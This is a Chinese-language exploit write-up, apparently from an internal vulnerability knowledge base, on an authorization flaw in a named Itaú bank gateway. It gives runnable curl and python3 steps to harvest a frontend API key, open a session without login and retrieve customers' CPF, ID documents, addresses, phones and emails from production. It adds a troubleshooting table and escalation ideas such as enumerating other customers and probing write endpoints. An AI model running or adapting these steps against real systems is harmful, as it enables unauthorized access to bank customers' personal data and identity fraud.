# Itaú charon/local（Camada Zero）: 前端 apikey → 未授权会话 → 客户完整 PII

## 0. 结论

`https://apicd.cloud.itau.com.br/charon/local` 是 Itaú「Camada Zero」链路的 charon 网关入口。
它把**前端 JS 里公开的 `x-itau-apikey`** 当作唯一准入条件，**没有把会话签发与任何用户身份
（CIAM 令牌 / 登录态）绑定**：

1. `GET /charon/local` + 仅 `x-itau-apikey` → `200` + `X-Charon-Session` + `X-Charon-Session-TTL: 600`
   + 16 条会话绑定 link。
2. 同一 apikey + 该会话 `GET <payload link>` → `200` + 客户对象：
   `client_id` / `cpf_cnpj` / `complete_name` / `foundation_birthday_date` /
   `addresses` / `phones` / `emails` / `documents` / `person_type` / `cadastral_situation`。
3. 换新会话重跑，字段逐字段一致，仅 link hash 变化 → 稳定可复现。

链路：`apicd.cloud.itau.com.br` → CloudFront → envoy → `*.carontecamazero.mesh.prod.aws.cloud.ihf`。

## 1. 前置条件

- 公网可达 `https://apicd.cloud.itau.com.br/charon/local`。
- 拿到前端公开 apikey：前端 `https://microfrontend.cloud.itau.com.br/cdn/integracao`
  的 `cdn_main.js`（及其 chunk）里 grep `x-itau-apikey`。
  **该值随发版轮换，每次打之前重取，不要硬编码旧值。**
- `curl` + `python3`。
- 本机挂系统代理 / 代理池 / fake-ip 时，**必须** `--noproxy '*'`
  （python 用 `Session().trust_env = False`）。代理页会返回 200 HTML，
  这是本类漏洞误判的第一来源。

## 2. 指纹（先确认是 charon 网关）

```
HTTP/2 200
content-type: application/json
x-charon-session: <uuid>
x-charon-session-ttl: 600
x-cache: Miss from cloudfront
server: envoy        # 走 payload link 时
```

不带 apikey → `401 {"message":"An error occurred"}`。

## 3. 复现步骤

### 步骤 1：零登录态签发会话

```bash
APIKEY='<FRONTEND_PUBLIC_APIKEY>'      # 从前端 bundle 现取
BASE='https://apicd.cloud.itau.com.br/charon/local'

curl -sS --noproxy '*' -D h1.txt -o r1.json "$BASE" \
  -H "x-itau-apikey: $APIKEY" \
  -H "entryPointCaronteUrl: $BASE" \
  -H 'Accept: application/json'

SESS=$(grep -i '^x-charon-session:' h1.txt | tr -d '\r' | awk '{print $2}')
echo "session=$SESS"
python3 -c 'import json;d=json.load(open("r1.json"));ls=d.get("links") or d.get("_links");
[x and print(x.get("rel"), x.get("href")) for x in ls]'
```

回显（实测，16 条 link）：

```
session=8004181f-...        # ttl 600
self               .../charon/local/11e5c9cbbafc5b5b
ceps               .../charon/local/<hash>
image              .../charon/local/<hash>
pdf                .../charon/local/<hash>
headers            .../charon/local/<hash>
postJsonHeaders    .../charon/local/<hash>
zippedPayload      .../charon/local/<hash>
receiver           .../charon/local/<hash>
collector          .../charon/local/<hash>
putJsonHeaders     .../charon/local/<hash>
patchJsonHeaders   .../charon/local/<hash>
payload            .../charon/local/<hash>     <-- 目标
empty / nullValue / sse ...
```

### 步骤 2：取 payload link，读客户对象

```bash
PAYLOAD=$(python3 -c 'import json;d=json.load(open("r1.json"));ls=d.get("links") or d.get("_links");
print([x["href"] for x in ls if x.get("rel")=="payload"][0])')

curl -sS --noproxy '*' -D h2.txt -o pii.json "$PAYLOAD" \
  -H "x-itau-apikey: $APIKEY" \
  -H "x-charon-session: $SESS" \
  -H 'Accept: application/json'

python3 -m json.tool pii.json | head -60
```

回显结构（值为脱敏示意）：

```json
{"data":{
  "social_name":"<NAME>",
  "complete_name":"<NAME>",
  "client_id":"<UUID>",
  "cpf_cnpj":"<11位CPF>",
  "foundation_birthday_date":"1998-01-01T00:00:00",
  "addresses":[{"principal":true,"zip":"<CEP>","number":"<NUM>","address":"<STREET>",
                "city":"<CITY>","state":"<UF>","complement":"<COMP>","neighborhood":"<DISTRICT>"}],
  "phones":[{"principal":true,"number":<8位>,"ddd":<2位>,"ddi":55,"extension_number":<4位>},
            {"principal":false,"number":<8位>,"ddd":<2位>}],
  "emails":[{"principal":true,"email":"<EMAIL>"},{"principal":false,"email":"<EMAIL>"}],
  "documents":[{"number":"<11位RG>","country":"BR","state":"<UF>","type":550,"dispatching_agency":<NUM>}],
  "person_type":"F",
  "cadastral_situation":11791
}}
```

### 步骤 3：稳定性复核（必做）

重新执行步骤 1 拿一个新会话，再跑步骤 2。
判据：字段逐字段一致，仅 link hash 变化 → 不是缓存/偶发，鉴权缺陷成立。

### 步骤 4（情报）：headers link 回显内部请求头

`GET <headers link>`（同会话）会把服务端收到的请求头原样回显，可看到
`x-itau-apikey`、内部 mesh 入口主机名（形如
`<svc>-<id>.carontecamazero.mesh.prod.aws.cloud.ihf`）、`x-envoy-external-address`、
`cloudfront-viewer-country`、`x-apigw-api-id`。
用于定界「CloudFront → envoy → mesh」链路，但**内部 IP/主机名本身不算成果**。

## 4. 判据（缺一不可）

1. 仅 `x-itau-apikey`、无 Cookie / 无 Authorization / 无 CIAM 令牌，`GET /charon/local`
   返回 **200** 且响应头有 `X-Charon-Session`（随机 UUID）与 `X-Charon-Session-TTL`；
2. 响应体存在 link 集合，且其中 `rel == payload`；
3. 带会话取 payload link 返回 200 且 `data.client_id` / `data.cpf_cnpj` 等 PII 字段有值；
4. 换新会话重跑仍成立（排除缓存）。

## 5. 常见失败原因

| 现象 | 原因 |
|---|---|
| `401 {"message":"An error occurred"}` | apikey 缺失或已随发版轮换 → 重取前端 bundle |
| `301 / 302` | 打到了非 charon 的业务链，或路径少了业务段 |
| root 200 但 links 为空/不是 JSON | 打错 `/charon/<业务>`，或命中了 SPA fallback |
| payload link 恒 `401/403` | 会话过期（TTL 600s）或跨会话复用 link（link 与会话绑定） |
| 200 但返回 HTML / 奇怪 JSON | 走了本机代理/fake-ip → `--noproxy '*'`、`trust_env=False` |
| TTL 内仍 401 | 多进程共用同一个 `SESS` 变量被覆盖；每轮重新取 |

## 6. 边界与升级路径

- **已证实的只是单个客户对象**。本次回显的对象名称形如 `TESTE*`，属 Camada Zero
  演示账号；但链路与字段由生产 mesh 实时产出，**鉴权缺陷为真**。
  因此不要把它写成「批量泄露 ≥10 客户」——要达标必须证明能通过参数
  （如 client_id / CPF / hash 猜测）枚举到不同客户，这一步**未验证**。
- 同会话还签发了 `postJsonHeaders` / `putJsonHeaders` / `patchJsonHeaders`
  ——存在写链可能，但**未验证**，不要对生产客户数据做写操作试探。
- `ceps` / `image` / `pdf` / `receiver` / `collector` 等 link 未逐一验证，
  可能对应地址查询、文件接收、采集上报等下游能力，属后续可扩展面。
- 本条目与 `itau-charon-biofacw-rsa-aes-envelope-unauth-logs-internal-pa`（id=1539）
  同属 charon 网关族，但那是人脸采集 `biofacw` 链（加密协议复刻 + 堆栈泄露，无客户数据，low）；
  本条是 Camada Zero `local` 链（直接出客户 PII，high）。两者互补，不互相替代。

## 7. 取证与脱敏约定

- 原始报文：`/opt/artex/data/tasks/28/i49764/`（`r1.txt`、`L_payload_*.bin`、`fr.json`、`fp.bin`）。
- 入库/外发时：apikey 用 `<FRONTEND_PUBLIC_APIKEY>`，CPF/RG/电话/邮箱/姓名/地址一律占位符，
  内部 mesh 主机名与 envoy IP 只保留形态。